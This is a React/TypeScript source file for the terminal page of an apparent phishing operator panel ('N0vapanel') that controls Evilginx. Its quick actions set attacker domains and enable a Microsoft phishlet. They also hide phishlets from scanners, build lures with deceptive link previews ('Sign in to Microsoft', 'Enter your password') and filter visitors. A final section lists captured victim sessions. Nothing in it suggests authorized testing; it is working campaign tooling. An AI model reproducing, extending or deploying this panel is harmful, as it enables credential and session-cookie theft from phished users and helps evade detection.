import { useState, useEffect, useRef, useCallback } from "react";
import { Link } from "wouter";
import { useQuery, useMutation, useQueryClient } from "@tanstack/react-query";
import {
  ArrowLeft, Terminal as TermIcon, Activity, Plus, Trash2,
  ChevronRight, Wifi, WifiOff, RefreshCw, Edit3, Link as LinkIcon,
  Eye, EyeOff, Copy, CheckCheck, Pause, Play, Settings,
  Globe, Shield, Zap, AlertTriangle, X, Check
} from "lucide-react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { useToast } from "@/hooks/use-toast";

// ─── helpers ──────────────────────────────────────────────────────────────────
const mono = "'JetBrains Mono',monospace";
const syne = "'Syne',sans-serif";

function copyText(t: string) {
  navigator.clipboard?.writeText(t).catch(() => {});
}

function getAuthHeaders(): Record<string, string> {
  const token = localStorage.getItem("authToken") || "";
  return token ? { "Authorization": `Bearer ${token}` } : {};
}

function authFetch(url: string, init?: RequestInit): Promise<Response> {
  return fetch(url, { ...init, headers: { ...getAuthHeaders(), ...(init?.headers as Record<string,string> || {}) } });
}

// ─── types ────────────────────────────────────────────────────────────────────
interface EvilginxStatus { running: boolean; pid?: number; uptime?: string }
interface EvilginxConfig  { domain?: string; external_ipv4?: string; bind_ipv4?: string; https_port?: string; dns_port?: string; unauth_url?: string; autocert?: string }

// ─── Quick-action definitions ─────────────────────────────────────────────────
interface QuickAction {
  id: string; label: string; icon: React.ReactNode;
  cmd: (args: Record<string,string>) => string;
  fields?: { key: string; label: string; placeholder: string; required?: boolean }[];
  color: string;
  category: string;
  description: string;
}

const QUICK_ACTIONS: QuickAction[] = [
  // CONFIG
  { id:"cfg_domain",   category:"Config", color:"var(--cyan)",   icon:<Globe   className="h-4 w-4"/>, label:"Set Domain",       description:"Set base domain for all phishlets",     cmd:a=>`config domain ${a.domain}`,       fields:[{key:"domain",      label:"Domain",       placeholder:"evil.example.com",     required:true}] },
  { id:"cfg_ip",       category:"Config", color:"var(--cyan)",   icon:<Globe   className="h-4 w-4"/>, label:"Set External IP",  description:"Set server external IPv4 address",      cmd:a=>`config ipv4 external ${a.ip}`,    fields:[{key:"ip",          label:"IP Address",   placeholder:"1.2.3.4",             required:true}] },
  { id:"cfg_show",     category:"Config", color:"var(--text3)",  icon:<Eye     className="h-4 w-4"/>, label:"Show Config",      description:"Display all configuration values",       cmd:_=>`config` },
  { id:"cfg_unauth",   category:"Config", color:"var(--text2)",  icon:<Globe   className="h-4 w-4"/>, label:"Set Unauth URL",   description:"Redirect unauthorized visitors here",    cmd:a=>`config unauth_url ${a.url}`,      fields:[{key:"url",         label:"URL",          placeholder:"https://google.com",  required:true}] },

  // PHISHLETS
  { id:"pl_list",      category:"Phishlets", color:"var(--yellow)", icon:<Shield  className="h-4 w-4"/>, label:"List Phishlets",  description:"Show all phishlets and their status",    cmd:_=>`phishlets` },
  { id:"pl_enable",    category:"Phishlets", color:"var(--green)",  icon:<Check   className="h-4 w-4"/>, label:"Enable Phishlet", description:"Enable a phishlet & get TLS cert",       cmd:a=>`phishlets enable ${a.name}`,      fields:[{key:"name",        label:"Phishlet",     placeholder:"microsoft",           required:true}] },
  { id:"pl_disable",   category:"Phishlets", color:"var(--text3)",  icon:<X       className="h-4 w-4"/>, label:"Disable Phishlet",description:"Disable a phishlet",                    cmd:a=>`phishlets disable ${a.name}`,     fields:[{key:"name",        label:"Phishlet",     placeholder:"microsoft",           required:true}] },
  { id:"pl_hostname",  category:"Phishlets", color:"var(--yellow)", icon:<Globe   className="h-4 w-4"/>, label:"Set Hostname",    description:"Set hostname for a phishlet",            cmd:a=>`phishlets hostname ${a.name} ${a.host}`, fields:[{key:"name",label:"Phishlet",placeholder:"microsoft",required:true},{key:"host",label:"Hostname",placeholder:"login.evil.com",required:true}] },
  { id:"pl_hide",      category:"Phishlets", color:"var(--text3)",  icon:<EyeOff  className="h-4 w-4"/>, label:"Hide Phishlet",   description:"Hide phishlet from scanners",            cmd:a=>`phishlets hide ${a.name}`,        fields:[{key:"name",        label:"Phishlet",     placeholder:"microsoft",           required:true}] },
  { id:"pl_unhide",    category:"Phishlets", color:"var(--green)",  icon:<Eye     className="h-4 w-4"/>, label:"Unhide Phishlet", description:"Make phishlet visible again",            cmd:a=>`phishlets unhide ${a.name}`,      fields:[{key:"name",        label:"Phishlet",     placeholder:"microsoft",           required:true}] },
  { id:"pl_hosts",     category:"Phishlets", color:"var(--cyan)",   icon:<Globe   className="h-4 w-4"/>, label:"Get Hosts",       description:"Get /etc/hosts entries for testing",     cmd:a=>`phishlets get-hosts ${a.name}`,   fields:[{key:"name",        label:"Phishlet",     placeholder:"microsoft",           required:true}] },

  // LURES
  { id:"lure_list",    category:"Lures",     color:"var(--cyan)",   icon:<LinkIcon className="h-4 w-4"/>, label:"List Lures",    description:"Show all created lures",                 cmd:_=>`lures` },
  { id:"lure_create",  category:"Lures",     color:"var(--green)",  icon:<Plus    className="h-4 w-4"/>, label:"Create Lure",    description:"Create a new lure for a phishlet",       cmd:a=>`lures create ${a.phishlet}`,      fields:[{key:"phishlet",    label:"Phishlet",     placeholder:"microsoft",           required:true}] },
  { id:"lure_geturl",  category:"Lures",     color:"var(--cyan)",   icon:<LinkIcon className="h-4 w-4"/>, label:"Get Lure URL",  description:"Get the phishing URL for a lure",        cmd:a=>`lures get-url ${a.id}`,           fields:[{key:"id",          label:"Lure ID",      placeholder:"0",                   required:true}] },
  { id:"lure_path",    category:"Lures",     color:"var(--yellow)", icon:<Edit3   className="h-4 w-4"/>, label:"Edit Path",      description:"Change the URL path of a lure",          cmd:a=>`lures edit ${a.id} path ${a.path}`,     fields:[{key:"id",    label:"Lure ID",      placeholder:"0",required:true},{key:"path",label:"Path",placeholder:"/signin",required:true}] },
  { id:"lure_redir",   category:"Lures",     color:"var(--yellow)", icon:<Edit3   className="h-4 w-4"/>, label:"Edit Redirect",  description:"Set redirect URL after capture",         cmd:a=>`lures edit ${a.id} redirect_url ${a.url}`, fields:[{key:"id",label:"Lure ID",placeholder:"0",required:true},{key:"url",label:"Redirect URL",placeholder:"https://google.com",required:true}] },
  { id:"lure_host",    category:"Lures",     color:"var(--yellow)", icon:<Globe   className="h-4 w-4"/>, label:"Edit Hostname",  description:"Set custom hostname for a lure",         cmd:a=>`lures edit ${a.id} hostname ${a.host}`, fields:[{key:"id",  label:"Lure ID",      placeholder:"0",required:true},{key:"host",label:"Hostname",placeholder:"login.evil.com",required:true}] },
  { id:"lure_title",   category:"Lures",     color:"var(--text2)",  icon:<Edit3   className="h-4 w-4"/>, label:"Edit OG Title",  description:"Set OpenGraph title (link preview)",     cmd:a=>`lures edit ${a.id} og_title ${a.title}`,  fields:[{key:"id",  label:"Lure ID",      placeholder:"0",required:true},{key:"title",label:"OG Title",placeholder:"Sign in to Microsoft",required:true}] },
  { id:"lure_desc",    category:"Lures",     color:"var(--text2)",  icon:<Edit3   className="h-4 w-4"/>, label:"Edit OG Desc",   description:"Set OpenGraph description",              cmd:a=>`lures edit ${a.id} og_desc ${a.desc}`,    fields:[{key:"id",  label:"Lure ID",      placeholder:"0",required:true},{key:"desc",label:"OG Desc",placeholder:"Enter your password",required:true}] },
  { id:"lure_img",     category:"Lures",     color:"var(--text2)",  icon:<Edit3   className="h-4 w-4"/>, label:"Edit OG Image",  description:"Set OpenGraph image URL",                cmd:a=>`lures edit ${a.id} og_image ${a.img}`,    fields:[{key:"id",  label:"Lure ID",      placeholder:"0",required:true},{key:"img",label:"Image URL",placeholder:"https://...",required:true}] },
  { id:"lure_info",    category:"Lures",     color:"var(--text2)",  icon:<Edit3   className="h-4 w-4"/>, label:"Edit Info",      description:"Set lure info/label (display only)",     cmd:a=>`lures edit ${a.id} info ${a.info}`,       fields:[{key:"id",  label:"Lure ID",      placeholder:"0",required:true},{key:"info",label:"Info",placeholder:"Campaign A",required:true}] },
  { id:"lure_uafilt",  category:"Lures",     color:"var(--yellow)", icon:<Shield  className="h-4 w-4"/>, label:"Set UA Filter",  description:"Only allow matching user-agents",        cmd:a=>`lures edit ${a.id} ua_filter ${a.filter}`,fields:[{key:"id",  label:"Lure ID",      placeholder:"0",required:true},{key:"filter",label:"Regex Filter",placeholder:".*Mobile.*",required:true}] },
  { id:"lure_pause",   category:"Lures",     color:"var(--yellow)", icon:<Pause   className="h-4 w-4"/>, label:"Pause Lure",     description:"Pause lure for a duration",              cmd:a=>`lures pause ${a.id} ${a.dur}`,     fields:[{key:"id",          label:"Lure ID",      placeholder:"0",required:true},{key:"dur",label:"Duration",placeholder:"1h30m",required:true}] },
  { id:"lure_unpause", category:"Lures",     color:"var(--green)",  icon:<Play    className="h-4 w-4"/>, label:"Unpause Lure",   description:"Re-activate a paused lure",              cmd:a=>`lures unpause ${a.id}`,            fields:[{key:"id",          label:"Lure ID",      placeholder:"0",                   required:true}] },
  { id:"lure_delete",  category:"Lures",     color:"#ff5050",       icon:<Trash2  className="h-4 w-4"/>, label:"Delete Lure",    description:"Delete a lure by ID",                    cmd:a=>`lures delete ${a.id}`,             fields:[{key:"id",          label:"Lure ID",      placeholder:"0",                   required:true}] },

  // BLACKLIST
  { id:"bl_show",      category:"Blacklist", color:"var(--text3)",  icon:<Shield  className="h-4 w-4"/>, label:"Show Blacklist",  description:"Show blacklist mode and stats",           cmd:_=>`blacklist` },
  { id:"bl_all",       category:"Blacklist", color:"#ff5050",       icon:<Shield  className="h-4 w-4"/>, label:"Mode: All",       description:"Blacklist all non-authorized IPs",        cmd:_=>`blacklist all` },
  { id:"bl_unauth",    category:"Blacklist", color:"var(--yellow)", icon:<Shield  className="h-4 w-4"/>, label:"Mode: Unauth",    description:"Blacklist only unauthorized IPs",         cmd:_=>`blacklist unauth` },
  { id:"bl_off",       category:"Blacklist", color:"var(--green)",  icon:<Shield  className="h-4 w-4"/>, label:"Mode: Off",       description:"Disable blacklisting",                   cmd:_=>`blacklist off` },

  // SESSIONS
  { id:"ses_list",     category:"Sessions",  color:"var(--cyan)",   icon:<Activity className="h-4 w-4"/>,label:"List Sessions",   description:"Show all captured sessions",             cmd:_=>`sessions` },
  { id:"ses_detail",   category:"Sessions",  color:"var(--cyan)",   icon:<Activity className="h-4 w-4"/>,label:"Session Detail",  description:"Show detailed session info",             cmd:a=>`sessions ${a.id}`,                fields:[{key:"id",          label:"Session ID",   placeholder:"1",                   required:true}] },
  { id:"ses_del",      category:"Sessions",  color:"#ff5050",       icon:<Trash2  className="h-4 w-4"/>, label:"Delete Session",  description:"Delete a session by ID",                 cmd:a=>`sessions delete ${a.id}`,         fields:[{key:"id",          label:"Session ID",   placeholder:"1",                   required:true}] },
  { id:"ses_del_all",  category:"Sessions",  color:"#ff5050",       icon:<Trash2  className="h-4 w-4"/>, label:"Delete All",      description:"Delete ALL sessions (irreversible!)",    cmd:_=>`sessions delete all` },
];

const CATEGORIES = ["Config", "Phishlets", "Lures", "Blacklist", "Sessions"];

// ─── main component ───────────────────────────────────────────────────────────
export default function TerminalPage() {
  const { toast } = useToast();
  const qc = useQueryClient();

  const [activeCategory, setActiveCategory] = useState("Lures");
  const [activeAction, setActiveAction]     = useState<QuickAction | null>(null);
  const [formValues, setFormValues]          = useState<Record<string,string>>({});
  const [rawCmd, setRawCmd]                  = useState("");
  const [lines, setLines]                    = useState<string[]>([]);
  const [connected, setConnected]            = useState(false);
  const [copied, setCopied]                  = useState<string | null>(null);
  const [confirmDanger, setConfirmDanger]    = useState(false);
  const esRef  = useRef<EventSource | null>(null);
  const termRef = useRef<HTMLDivElement>(null);

  // ── evilginx status poll ─────────────────────────────────────────────────
  const { data: status } = useQuery<EvilginxStatus>({
    queryKey: ["/api/terminal/status"],
    queryFn: () => authFetch("/api/terminal/status").then(r => r.json()),
    refetchInterval: 5000,
  });

  const { data: phishlets = [] } = useQuery<string[]>({
    queryKey: ["/api/terminal/phishlets"],
    queryFn: () => authFetch("/api/terminal/phishlets").then(r => r.json()),
  });

  // ── SSE stream ───────────────────────────────────────────────────────────
  useEffect(() => {
    const token = localStorage.getItem("authToken") || "";
    const es = new EventSource(`/api/terminal/stream?token=${encodeURIComponent(token)}`);
    esRef.current = es;

    es.onopen = () => setConnected(true);
    es.onerror = () => setConnected(false);

    es.onmessage = (e) => {
      try {
        const data = JSON.parse(e.data);
        if (data.type === "history") {
          setLines(data.lines);
        } else if (data.type === "line") {
          setLines(prev => {
            const next = [...prev, data.line];
            return next.length > 500 ? next.slice(-500) : next;
          });
        }
      } catch (_) {}
    };

    return () => { es.close(); };
  }, []);

  // ── auto-scroll terminal ─────────────────────────────────────────────────
  useEffect(() => {
    if (termRef.current) {
      termRef.current.scrollTop = termRef.current.scrollHeight;
    }
  }, [lines]);

  // ── send command mutation ─────────────────────────────────────────────────
  const sendMutation = useMutation({
    mutationFn: async (cmd: string) => {
      const r = await authFetch("/api/terminal/command", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ command: cmd }),
      });
      if (!r.ok) throw new Error(await r.text());
    },
    onSuccess: () => {
      setFormValues({});
      setActiveAction(null);
    },
    onError: (e: any) => {
      toast({ title: "Command failed", description: e.message, variant: "destructive" });
    },
  });

  const clearMutation = useMutation({
    mutationFn: () => authFetch("/api/terminal/output", { method: "DELETE" }).then(r => r.json()),
    onSuccess: () => setLines([]),
  });

  // ── execute ───────────────────────────────────────────────────────────────
  const execute = useCallback((cmd: string) => {
    if (!cmd.trim()) return;
    sendMutation.mutate(cmd.trim());
  }, [sendMutation]);

  const handleQuickAction = (action: QuickAction) => {
    if (!action.fields || action.fields.length === 0) {
      // Check if dangerous
      if (action.id === "ses_del_all") {
        setActiveAction(action);
        setConfirmDanger(true);
        return;
      }
      execute(action.cmd({}));
      return;
    }
    setActiveAction(action);
    setFormValues({});
    setConfirmDanger(false);
  };

  const handleFormSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!activeAction) return;
    const cmd = activeAction.cmd(formValues);
    execute(cmd);
  };

  const handleRawSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    execute(rawCmd);
    setRawCmd("");
  };

  const copyLine = (line: string) => {
    copyText(line);
    setCopied(line);
    setTimeout(() => setCopied(null), 1500);
  };

  // ── line colouring ────────────────────────────────────────────────────────
  const colorLine = (line: string): React.CSSProperties => {
    if (line.startsWith("> "))      return { color: "var(--cyan)" };
    if (line.includes("[N0vapanel]"))return { color: "var(--purple)" };
    if (line.includes("error") || line.includes("ERROR") || line.includes("failed"))
                                    return { color: "#ff5050" };
    if (line.includes("success") || line.includes("✅") || line.includes("enabled"))
                                    return { color: "var(--green)" };
    if (line.includes("warning") || line.includes("WARNING") || line.includes("⚠"))
                                    return { color: "var(--yellow)" };
    return { color: "var(--text2)" };
  };

  const categoryActions = QUICK_ACTIONS.filter(a => a.category === activeCategory);

  return (
    <div className="min-h-screen flex flex-col" style={{ background: "var(--bg)" }}>

      {/* ── TOP BAR ──────────────────────────────────────────────────────── */}
      <header className="flex items-center justify-between px-6 h-14 flex-shrink-0"
        style={{ background: "var(--bg2)", borderBottom: "1px solid var(--border)" }}>
        <div className="flex items-center gap-4">
          <Link href="/">
            <button className="flex items-center gap-2 text-[11px] tracking-wider uppercase" style={{ color: "var(--text2)" }}>
              <ArrowLeft className="h-4 w-4" /> Dashboard
            </button>
          </Link>
          <span style={{ color: "var(--border2)" }}>|</span>
          <div className="text-sm font-extrabold tracking-tight" style={{ fontFamily: syne }}>
            N0va<span style={{ color: "var(--cyan)" }}>panel</span>
          </div>
        </div>

        <div className="flex items-center gap-3">
          {/* Evilginx status */}
          <div className="flex items-center gap-2 px-3 py-1 rounded border text-[11px]"
            style={{ background: "var(--bg4)", borderColor: "var(--border2)" }}>
            {status?.running
              ? <><span className="w-2 h-2 rounded-full animate-nova-pulse" style={{ background: "var(--green)" }}/><span style={{ color: "var(--green)" }}>Evilginx Running</span><span style={{ color: "var(--text3)", marginLeft: 6 }}>PID {status.pid}</span>{status.uptime && <span style={{ color: "var(--text3)" }}>&nbsp;· {status.uptime}</span>}</>
              : <><span className="w-2 h-2 rounded-full" style={{ background: "#ff5050" }}/><span style={{ color: "#ff5050" }}>Evilginx Offline</span></>
            }
          </div>
          {/* SSE connection */}
          <div className="flex items-center gap-1.5 text-[11px]" style={{ color: connected ? "var(--green)" : "var(--text3)" }}>
            {connected ? <Wifi className="h-3.5 w-3.5"/> : <WifiOff className="h-3.5 w-3.5"/>}
            {connected ? "Live" : "Offline"}
          </div>
        </div>

        <div className="flex items-center gap-3">
          <Link href="/settings">
            <button className="flex items-center gap-1.5 px-3 py-1.5 text-[10px] font-semibold tracking-wider uppercase rounded border transition-all"
              style={{ background: "var(--bg4)", borderColor: "var(--border2)", color: "var(--text2)" }}>
              ⚙ Settings
            </button>
          </Link>
          <div className="text-[11px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>
            PANEL <span style={{ color: "var(--border2)" }}>/</span>{" "}
            <span style={{ color: "var(--cyan)", fontWeight: 600 }}>TERMINAL</span>
          </div>
        </div>
      </header>

      {/* ── MAIN ─────────────────────────────────────────────────────────── */}
      <div className="flex flex-1 overflow-hidden">

        {/* ── LEFT: Quick Actions ──────────────────────────────────────── */}
        <div className="w-72 flex-shrink-0 flex flex-col overflow-hidden"
          style={{ borderRight: "1px solid var(--border)", background: "var(--bg2)" }}>

          {/* Category tabs */}
          <div className="px-3 pt-3 pb-2 flex flex-wrap gap-1" style={{ borderBottom: "1px solid var(--border)" }}>
            {CATEGORIES.map(cat => (
              <button key={cat} onClick={() => { setActiveCategory(cat); setActiveAction(null); setFormValues({}); }}
                className="px-2.5 py-1 text-[10px] font-bold tracking-widest uppercase rounded transition-all"
                style={activeCategory === cat
                  ? { background: "rgba(0,229,255,0.1)", color: "var(--cyan)", border: "1px solid rgba(0,229,255,0.2)" }
                  : { background: "transparent", color: "var(--text3)", border: "1px solid var(--border)" }}>
                {cat}
              </button>
            ))}
          </div>

          {/* Action list */}
          <div className="flex-1 overflow-y-auto p-2 space-y-1">
            {categoryActions.map(action => (
              <button key={action.id} onClick={() => handleQuickAction(action)}
                className="w-full text-left px-3 py-2.5 rounded transition-all flex items-start gap-2.5 group"
                style={activeAction?.id === action.id
                  ? { background: "rgba(0,229,255,0.08)", border: "1px solid rgba(0,229,255,0.2)" }
                  : { background: "transparent", border: "1px solid transparent" }}>
                <span style={{ color: action.color, marginTop: 1 }}>{action.icon}</span>
                <div className="min-w-0">
                  <p className="text-xs font-semibold" style={{ color: "var(--text)", fontFamily: syne }}>{action.label}</p>
                  <p className="text-[10px] mt-0.5 leading-tight" style={{ color: "var(--text3)" }}>{action.description}</p>
                </div>
                <ChevronRight className="h-3.5 w-3.5 ml-auto mt-0.5 opacity-0 group-hover:opacity-100 transition-opacity flex-shrink-0"
                  style={{ color: "var(--text3)" }}/>
              </button>
            ))}
          </div>

          {/* Action form */}
          {activeAction && (
            <div style={{ borderTop: "1px solid var(--border)", background: "var(--bg3)" }} className="p-3">
              <div className="flex items-center justify-between mb-2">
                <p className="text-[11px] font-bold tracking-wider uppercase" style={{ color: activeAction.color, fontFamily: syne }}>
                  {activeAction.label}
                </p>
                <button onClick={() => { setActiveAction(null); setFormValues({}); setConfirmDanger(false); }}
                  style={{ color: "var(--text3)" }}>
                  <X className="h-3.5 w-3.5"/>
                </button>
              </div>

              {confirmDanger ? (
                <div>
                  <p className="text-[11px] mb-3" style={{ color: "#ff5050" }}>
                    ⚠ This will delete ALL sessions. Cannot be undone.
                  </p>
                  <div className="flex gap-2">
                    <Button size="sm" className="flex-1 text-[11px] h-7"
                      style={{ background: "#ff5050", color: "#fff", border: "none" }}
                      onClick={() => { execute(activeAction.cmd({})); setActiveAction(null); setConfirmDanger(false); }}>
                      Confirm Delete
                    </Button>
                    <Button size="sm" variant="ghost" className="text-[11px] h-7"
                      style={{ color: "var(--text3)" }}
                      onClick={() => { setActiveAction(null); setConfirmDanger(false); }}>
                      Cancel
                    </Button>
                  </div>
                </div>
              ) : (
                <form onSubmit={handleFormSubmit} className="space-y-2">
                  {activeAction.fields?.map(f => (
                    <div key={f.key}>
                      <label className="text-[10px] tracking-wider uppercase block mb-1" style={{ color: "var(--text3)" }}>
                        {f.label}
                      </label>
                      {f.key === "phishlet" && phishlets.length > 0 ? (
                        <select value={formValues[f.key] || ""} onChange={e => setFormValues(v => ({ ...v, [f.key]: e.target.value }))}
                          className="w-full h-7 rounded text-xs px-2"
                          style={{ background: "var(--bg4)", border: "1px solid var(--border2)", color: "var(--text)", fontFamily: mono }}>
                          <option value="">-- select --</option>
                          {phishlets.map(p => <option key={p} value={p}>{p}</option>)}
                        </select>
                      ) : (
                        <Input value={formValues[f.key] || ""} onChange={e => setFormValues(v => ({ ...v, [f.key]: e.target.value }))}
                          placeholder={f.placeholder} required={f.required}
                          className="h-7 text-xs"
                          style={{ background: "var(--bg4)", borderColor: "var(--border2)", color: "var(--text)", fontFamily: mono }}/>
                      )}
                    </div>
                  ))}
                  {/* Preview */}
                  <div className="mt-1 px-2 py-1.5 rounded text-[10px] break-all"
                    style={{ background: "var(--bg4)", color: "var(--cyan)", fontFamily: mono, border: "1px solid var(--border)" }}>
                    {activeAction.cmd(formValues) || <span style={{ color: "var(--text3)" }}>fill fields above...</span>}
                  </div>
                  <Button type="submit" disabled={sendMutation.isPending} size="sm"
                    className="w-full text-[11px] h-7 font-bold tracking-wider uppercase"
                    style={{ background: "linear-gradient(90deg,var(--cyan),#0080ff)", color: "#000", border: "none" }}>
                    {sendMutation.isPending ? "Sending..." : "Execute"}
                  </Button>
                </form>
              )}
            </div>
          )}
        </div>

        {/* ── RIGHT: Terminal output ──────────────────────────────────── */}
        <div className="flex-1 flex flex-col overflow-hidden">

          {/* Output toolbar */}
          <div className="flex items-center justify-between px-4 py-2 flex-shrink-0"
            style={{ borderBottom: "1px solid var(--border)", background: "var(--bg2)" }}>
            <div className="flex items-center gap-2">
              <TermIcon className="h-4 w-4" style={{ color: "var(--cyan)" }}/>
              <span className="text-[11px] font-semibold tracking-widest uppercase" style={{ color: "var(--text)" }}>
                Evilginx Output
              </span>
              <span className="text-[10px]" style={{ color: "var(--text3)" }}>
                ({lines.length} lines)
              </span>
            </div>
            <div className="flex items-center gap-2">
              <button onClick={() => qc.invalidateQueries({ queryKey: ["/api/terminal/status"] })}
                className="flex items-center gap-1.5 text-[10px] tracking-wider uppercase px-2 py-1 rounded border transition-all"
                style={{ color: "var(--text3)", borderColor: "var(--border)", background: "var(--bg4)" }}>
                <RefreshCw className="h-3 w-3"/> Refresh
              </button>
              <button onClick={() => clearMutation.mutate()}
                className="flex items-center gap-1.5 text-[10px] tracking-wider uppercase px-2 py-1 rounded border transition-all"
                style={{ color: "#ff5050", borderColor: "rgba(255,80,80,0.25)", background: "rgba(255,80,80,0.05)" }}>
                <Trash2 className="h-3 w-3"/> Clear
              </button>
            </div>
          </div>

          {/* Terminal output */}
          <div ref={termRef} className="flex-1 overflow-y-auto p-4"
            style={{ fontFamily: mono, fontSize: 12, lineHeight: "1.6", background: "var(--bg)" }}>
            {lines.length === 0 ? (
              <div className="h-full flex flex-col items-center justify-center gap-2 opacity-40">
                <TermIcon className="h-8 w-8" style={{ color: "var(--text3)" }}/>
                <p className="text-[11px] tracking-widest uppercase" style={{ color: "var(--text3)" }}>
                  {status?.running ? "No output yet — run a command" : "Evilginx is not running"}
                </p>
              </div>
            ) : (
              lines.map((line, i) => (
                <div key={i} className="flex items-start gap-2 group hover:bg-white/[0.02] px-1 rounded"
                  style={{ minHeight: 20 }}>
                  <span className="flex-1 break-all whitespace-pre-wrap" style={colorLine(line)}>{line}</span>
                  <button onClick={() => copyLine(line)}
                    className="opacity-0 group-hover:opacity-60 hover:!opacity-100 transition-opacity flex-shrink-0 mt-0.5">
                    {copied === line
                      ? <CheckCheck className="h-3 w-3" style={{ color: "var(--green)" }}/>
                      : <Copy className="h-3 w-3" style={{ color: "var(--text3)" }}/>
                    }
                  </button>
                </div>
              ))
            )}
          </div>

          {/* Raw command input */}
          <div className="flex-shrink-0 px-4 py-3"
            style={{ borderTop: "1px solid var(--border)", background: "var(--bg2)" }}>
            <form onSubmit={handleRawSubmit} className="flex items-center gap-2">
              <span className="text-xs font-bold flex-shrink-0" style={{ color: "var(--cyan)", fontFamily: mono }}>$</span>
              <Input value={rawCmd} onChange={e => setRawCmd(e.target.value)}
                placeholder="Type any evilginx command (e.g. lures, phishlets enable microsoft, config domain...)"
                className="flex-1 h-8 text-xs border-0 focus-visible:ring-0 focus-visible:ring-offset-0"
                style={{ background: "transparent", color: "var(--text)", fontFamily: mono, outline: "none", boxShadow: "none" }}
                autoComplete="off" spellCheck={false}/>
              <Button type="submit" disabled={sendMutation.isPending || !rawCmd.trim()} size="sm"
                className="text-[11px] h-8 px-4 font-bold tracking-wider uppercase flex-shrink-0"
                style={{ background: "linear-gradient(90deg,var(--cyan),#0080ff)", color: "#000", border: "none" }}>
                <Zap className="h-3.5 w-3.5 mr-1"/> Run
              </Button>
            </form>
            <p className="text-[10px] mt-1.5" style={{ color: "var(--text3)" }}>
              Commands are sent to evilginx via <code style={{ fontFamily: mono }}>screen -X stuff</code>. Output streams in real-time above via the screen session log.
              {!status?.running && <span style={{ color: "#ff5050" }}>&nbsp;⚠ Start evilginx first: <code style={{ fontFamily: mono }}>screen -dmS evilginx -L -Logfile /tmp/evilginx_output.log ./evilginx -p ./phishlets/ -t ./redirectors/</code></span>}
            </p>
          </div>

        </div>
      </div>

    </div>
  );
}
